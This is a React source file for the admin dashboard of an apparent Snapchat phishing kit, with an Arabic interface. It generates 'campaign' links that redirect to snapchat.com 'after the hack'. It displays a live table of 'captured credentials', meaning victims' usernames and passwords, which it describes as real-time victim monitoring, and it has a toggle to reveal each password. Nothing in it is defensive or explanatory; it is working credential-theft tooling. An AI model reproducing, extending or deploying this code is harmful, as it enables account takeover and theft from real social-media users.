import React, { useState, useEffect } from 'react';
import { Ghost, Copy, Check, ExternalLink, Shield, Plus, ArrowRight, LogOut, RefreshCw, Eye, EyeOff, LogIn, List, Trash2 } from 'lucide-react';
import { motion, AnimatePresence } from 'motion/react';

interface Log {
  id: string;
  username: string;
  password?: string;
  linkId?: string;
  timestamp: string;
  serverTimestamp?: string;
}

interface Link {
  id: string;
  title: string;
  redirectUrl: string;
  creatorId: string;
  createdAt: string;
}

export default function Dashboard() {
  const [isAdmin, setIsAdmin] = useState<boolean>(false);
  const [authLoading, setAuthLoading] = useState(true);
  const [activeTab, setActiveTab] = useState<'create' | 'logs'>('logs');
  const [title, setTitle] = useState('');
  const [redirectUrl, setRedirectUrl] = useState('https://www.snapchat.com');
  const [logs, setLogs] = useState<Log[]>([]);
  const [links, setLinks] = useState<Link[]>([]);
  const [isCreating, setIsCreating] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const [generatedLink, setGeneratedLink] = useState<string | null>(null);
  const [visiblePasswords, setVisiblePasswords] = useState<Set<string>>(new Set());

  useEffect(() => {
    const adminCheck = sessionStorage.getItem('isAdmin') === 'true';
    setIsAdmin(adminCheck);
    setAuthLoading(false);
  }, []);

  const fetchLogs = async () => {
    try {
      const response = await fetch('/api/logs');
      if (!response.ok) throw new Error('فشل جلب السجلات');
      const data = await response.json();
      
      data.sort((a: any, b: any) => {
        return new Date(b.timestamp || b.serverTimestamp).getTime() - 
               new Date(a.timestamp || a.serverTimestamp).getTime();
      });

      setLogs(data);
    } catch (err) {
      console.error('Logs fetch error:', err);
    }
  };

  const fetchLinks = async () => {
    try {
      const response = await fetch('/api/links');
      if (!response.ok) throw new Error('فشل جلب الروابط');
      const data = await response.json();
      setLinks(data);

      if (data.length === 0) {
        const id = 'main-campaign';
        await fetch('/api/links', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            id,
            title: 'الحملة الرئيسية',
            redirectUrl: 'https://www.snapchat.com',
            creatorId: 'admin'
          })
        });
        fetchLinks();
      }
    } catch (err) {
      console.error('Links fetch error:', err);
    }
  };

  useEffect(() => {
    if (!isAdmin) return;
    fetchLogs();
    fetchLinks();
    const interval = setInterval(fetchLogs, 5000);
    return () => clearInterval(interval);
  }, [isAdmin]);

  const handleLogout = () => {
    sessionStorage.removeItem('isAdmin');
    window.location.href = '/';
  };

  const togglePasswordVisibility = (logId: string) => {
    const next = new Set(visiblePasswords);
    if (next.has(logId)) next.delete(logId);
    else next.add(logId);
    setVisiblePasswords(next);
  };

  const handleCreate = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!isAdmin) return;
    setIsCreating(true);
    setError(null);
    try {
      const id = Math.random().toString(36).substring(2, 9);
      const linkData = {
        id,
        title,
        redirectUrl,
        creatorId: 'admin'
      };
      
      const response = await fetch('/api/links', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(linkData)
      });

      if (!response.ok) throw new Error('فشل إنشاء الرابط على الخادم');
      const savedLink = await response.json();
      
      let origin = window.location.origin;
      setGeneratedLink(`${origin}/s/${id}`);
      setTitle('');
      setRedirectUrl('https://www.snapchat.com');
      setLinks(prev => [...prev, savedLink]);
    } catch (err: any) {
      setError(err.message);
    } finally {
      setIsCreating(false);
    }
  };

  const copyToClipboard = (text: string) => {
    const tempInput = document.createElement('input');
    tempInput.value = text;
    document.body.appendChild(tempInput);
    tempInput.select();
    document.execCommand('copy');
    document.body.removeChild(tempInput);
    alert('تم نسخ الرابط!');
  };

  if (authLoading) return <div className="min-h-screen bg-black flex items-center justify-center"><RefreshCw className="w-8 h-8 text-[#FFFC00] animate-spin" /></div>;

  if (!isAdmin) {
    return (
      <div className="min-h-screen bg-[#F0F2F5] flex items-center justify-center p-4 text-center" dir="rtl">
        <motion.div initial={{ opacity: 0, scale: 0.9 }} animate={{ opacity: 1, scale: 1 }} className="bg-white p-12 rounded-[40px] shadow-xl max-w-md w-full space-y-8">
          <div className="w-20 h-20 bg-[#FFFC00] rounded-3xl flex items-center justify-center mx-auto shadow-lg rotate-3">
            <Ghost className="w-12 h-12 text-black" fill="currentColor" />
          </div>
          <div className="space-y-2">
            <h1 className="text-3xl font-black italic tracking-tighter uppercase">دخول المشرف</h1>
            <p className="text-gray-500 font-medium">غير مسموح بالدخول. يرجى تسجيل الدخول من البوابة.</p>
          </div>
          <button onClick={() => window.location.href = '/'} className="w-full bg-black text-white font-black py-5 rounded-full flex items-center justify-center gap-4 text-lg hover:scale-105 active:scale-95 transition-all">
            <LogIn className="w-6 h-6" /> العودة للرئيسية
          </button>
        </motion.div>
      </div>
    );
  }

  return (
    <div className="min-h-screen bg-[#F0F2F5] flex flex-col md:flex-row font-sans" dir="rtl">
      {/* Sidebar */}
      <div className="w-full md:w-80 bg-black text-white p-8 flex flex-col gap-12 shrink-0">
        <div className="flex items-center gap-4">
          <div className="w-14 h-14 bg-[#FFFC00] rounded-2xl flex items-center justify-center shadow-lg rotate-2">
            <Ghost className="w-8 h-8 text-black" fill="currentColor" />
          </div>
          <div className="hidden md:block truncate">
            <span className="text-xl font-black italic uppercase block tracking-tighter leading-none">سناب برو</span>
            <span className="text-[10px] font-bold text-[#FFFC00] opacity-80">جلسة رئيسية محلية</span>
          </div>
        </div>
        <div className="flex-1 space-y-4">
          <button onClick={() => setActiveTab('create')} className={`w-full flex items-center gap-4 px-6 py-4 rounded-2xl font-black italic uppercase text-sm transition-all shadow-md ${activeTab === 'create' ? 'bg-[#FFFC00] text-black scale-105' : 'bg-white/5 text-white/50 hover:bg-white/10'}`}>
            <Plus className="w-5 h-5" /> إنشاء رابط
          </button>
          <button onClick={() => setActiveTab('logs')} className={`w-full flex items-center gap-4 px-6 py-4 rounded-2xl font-black italic uppercase text-sm transition-all shadow-md ${activeTab === 'logs' ? 'bg-[#FFFC00] text-black scale-105' : 'bg-white/5 text-white/50 hover:bg-white/10'}`}>
            <List className="w-5 h-5" /> سجلات الدخول
          </button>
        </div>
        <button onClick={handleLogout} className="mt-auto flex items-center gap-4 px-6 py-4 bg-white/5 text-white/30 rounded-2xl font-bold text-sm hover:bg-white/10 hover:text-red-400 transition-all">
          <LogOut className="w-5 h-5" /> تسجيل الخروج
        </button>
      </div>

      {/* Main Content */}
      <div className="flex-1 p-4 md:p-12 overflow-y-auto max-h-screen">
        <AnimatePresence mode="wait">
          {activeTab === 'create' ? (
            <motion.div key="create" initial={{ opacity: 0, y: 20 }} animate={{ opacity: 1, y: 0 }} exit={{ opacity: 0, y: -20 }} className="max-w-4xl mx-auto space-y-12">
              <div className="space-y-4">
                <h1 className="text-5xl font-black tracking-tighter italic uppercase text-black">صناعة الحملات</h1>
                <p className="text-gray-500 font-medium text-lg italic max-w-lg">أنشئ روابط سناب شات مخصصة لتتبع الضحايا في الوقت الفيلي.</p>
              </div>

              <div className="grid grid-cols-1 lg:grid-cols-2 gap-12">
                <div className="bg-white p-10 rounded-[40px] shadow-sm border border-gray-100 space-y-8">
                  <div className="flex items-center gap-3 text-black">
                    <div className="w-8 h-8 bg-gray-100 rounded-lg flex items-center justify-center"><Plus className="w-4 h-4" /></div>
                    <span className="font-black italic uppercase text-sm">حملة جديدة</span>
                  </div>
                  <form onSubmit={handleCreate} className="space-y-6">
                    <div className="space-y-2">
                      <label className="text-xs font-black text-gray-400 uppercase mr-4">اسم الحملة</label>
                      <input type="text" value={title} onChange={(e) => setTitle(e.target.value)} placeholder="مثلاً: مسابقة سناب" className="w-full bg-[#F0F2F5] px-6 py-5 rounded-2xl font-bold focus:ring-4 focus:ring-[#FFFC00] transition-all outline-none" required />
                    </div>
                    <div className="space-y-2">
                      <label className="text-xs font-black text-gray-400 uppercase mr-4">رابط التوجيه (بعد الاختراق)</label>
                      <input type="url" value={redirectUrl} onChange={(e) => setRedirectUrl(e.target.value)} placeholder="https://snapchat.com" className="w-full bg-[#F0F2F5] px-6 py-5 rounded-2xl font-bold focus:ring-4 focus:ring-[#FFFC00] transition-all outline-none" required />
                    </div>
                    {error && <div className="text-red-500 text-sm font-bold text-center bg-red-50 py-3 rounded-xl">{error}</div>}
                    <button type="submit" disabled={isCreating} className="w-full bg-black text-white font-black py-5 rounded-2xl text-lg flex items-center justify-center gap-4 shadow-xl hover:scale-105 active:scale-95 transition-all disabled:opacity-50">
                      {isCreating ? <RefreshCw className="w-6 h-6 animate-spin" /> : <><Plus className="w-6 h-6" /> توليد الرابط</>}
                    </button>
                  </form>
                </div>

                <div className="space-y-6">
                   <div className="flex items-center gap-3 text-black">
                    <div className="w-8 h-8 bg-gray-100 rounded-lg flex items-center justify-center"><List className="w-4 h-4" /></div>
                    <span className="font-black italic uppercase text-sm">روابطك النشطة</span>
                  </div>
                  <div className="space-y-4">
                    {links.map(link => (
                      <div key={link.id} className="bg-white p-6 rounded-3xl shadow-sm border border-gray-100 group flex items-center justify-between">
                        <div>
                          <h3 className="font-black text-lg italic text-black">{link.title}</h3>
                          <p className="text-xs text-gray-400 font-bold uppercase">{link.id}</p>
                        </div>
                        <button onClick={() => copyToClipboard(`${window.location.origin}/s/${link.id}`)} className="p-4 bg-gray-50 text-black hover:bg-[#FFFC00] rounded-2xl transition-all">
                          <Copy className="w-5 h-5" />
                        </button>
                      </div>
                    ))}
                  </div>
                </div>
              </div>

              {generatedLink && (
                <motion.div initial={{ opacity: 0, scale: 0.95 }} animate={{ opacity: 1, scale: 1 }} className="bg-[#FFFC00] p-10 rounded-[40px] shadow-2xl space-y-6">
                  <div className="flex items-center justify-between">
                    <h3 className="text-2xl font-black italic uppercase">جاهز للنشر!</h3>
                    <Check className="w-8 h-8" />
                  </div>
                  <div className="bg-white/40 p-6 rounded-3xl flex items-center justify-between gap-4 backdrop-blur-sm">
                    <span className="font-mono text-lg font-bold text-black break-all">{generatedLink}</span>
                    <button onClick={() => copyToClipboard(generatedLink)} className="p-4 bg-black text-[#FFFC00] rounded-xl hover:scale-110 active:scale-90 transition-all shrink-0">
                      <Copy className="w-6 h-6" />
                    </button>
                  </div>
                </motion.div>
              )}
            </motion.div>
          ) : (
            <div className="space-y-8">
                <div className="flex items-center justify-between">
                  <div>
                    <h1 className="text-4xl font-black tracking-tight mb-2 italic uppercase">بيانات الاعتماد الملتقطة</h1>
                    <p className="text-gray-500 font-medium text-lg italic">مراقبة الضحايا في الوقت الفعلي.</p>
                  </div>
                  <div className="flex gap-4 items-center">
                    <div className="px-6 py-2 bg-[#FFFC00] text-black font-black italic rounded-full text-sm shadow-md">مشاهدة {logs.length}</div>
                  </div>
                </div>

              <div className="bg-white rounded-[40px] shadow-sm border border-gray-100 overflow-hidden">
                <div className="overflow-x-auto">
                  <table className="w-full text-right">
                    <thead>
                      <tr className="border-b border-gray-100">
                        <th className="px-8 py-6 text-xs font-black text-gray-400 uppercase italic">حملة</th>
                        <th className="px-8 py-6 text-xs font-black text-gray-400 uppercase italic">اسم المستخدم</th>
                        <th className="px-8 py-6 text-xs font-black text-gray-400 uppercase italic">كلمة المرور</th>
                        <th className="px-8 py-6 text-xs font-black text-gray-400 uppercase italic">الطابع الزمني</th>
                      </tr>
                    </thead>
                    <tbody className="divide-y divide-gray-50">
                      {logs.length === 0 ? (
                        <tr>
                          <td colSpan={4} className="px-8 py-20 text-center">
                            <div className="flex flex-col items-center gap-4 opacity-20">
                              <Ghost className="w-16 h-16" />
                              <p className="font-black italic text-xl">انتظار حركة المرور...</p>
                            </div>
                          </td>
                        </tr>
                      ) : (
                        logs.map((log) => (
                          <motion.tr initial={{ opacity: 0 }} animate={{ opacity: 1 }} key={log.id} className="hover:bg-gray-50/50 transition-colors">
                            <td className="px-8 py-6">
                              <span className="px-3 py-1 bg-gray-100 text-[10px] font-black italic uppercase rounded-full text-gray-500 tracking-tighter">{log.linkId || 'عام'}</span>
                            </td>
                            <td className="px-8 py-6">
                              <div className="flex items-center gap-3">
                                <div className="w-8 h-8 bg-[#FFFC00]/10 rounded-full flex items-center justify-center"><Ghost className="w-4 h-4 text-black" /></div>
                                <span className="font-black text-black">{log.username}</span>
                              </div>
                            </td>
                            <td className="px-8 py-6">
                              <div className="flex items-center gap-3">
                                <input type={visiblePasswords.has(log.id) ? "text" : "password"} value={log.password} readOnly className="bg-transparent font-mono font-bold text-sm outline-none w-24" />
                                <button onClick={() => togglePasswordVisibility(log.id)} className="text-gray-400 hover:text-black p-1">
                                  {visiblePasswords.has(log.id) ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                                </button>
                              </div>
                            </td>
                            <td className="px-8 py-6">
                                <p className="text-xs font-bold text-gray-400">{new Date(log.timestamp || log.serverTimestamp || '').toLocaleString('ar-SA')}</p>
                            </td>
                          </motion.tr>
                        ))
                      )}
                    </tbody>
                  </table>
                </div>
              </div>
            </div>
          )}
        </AnimatePresence>
      </div>
    </div>
  );
}
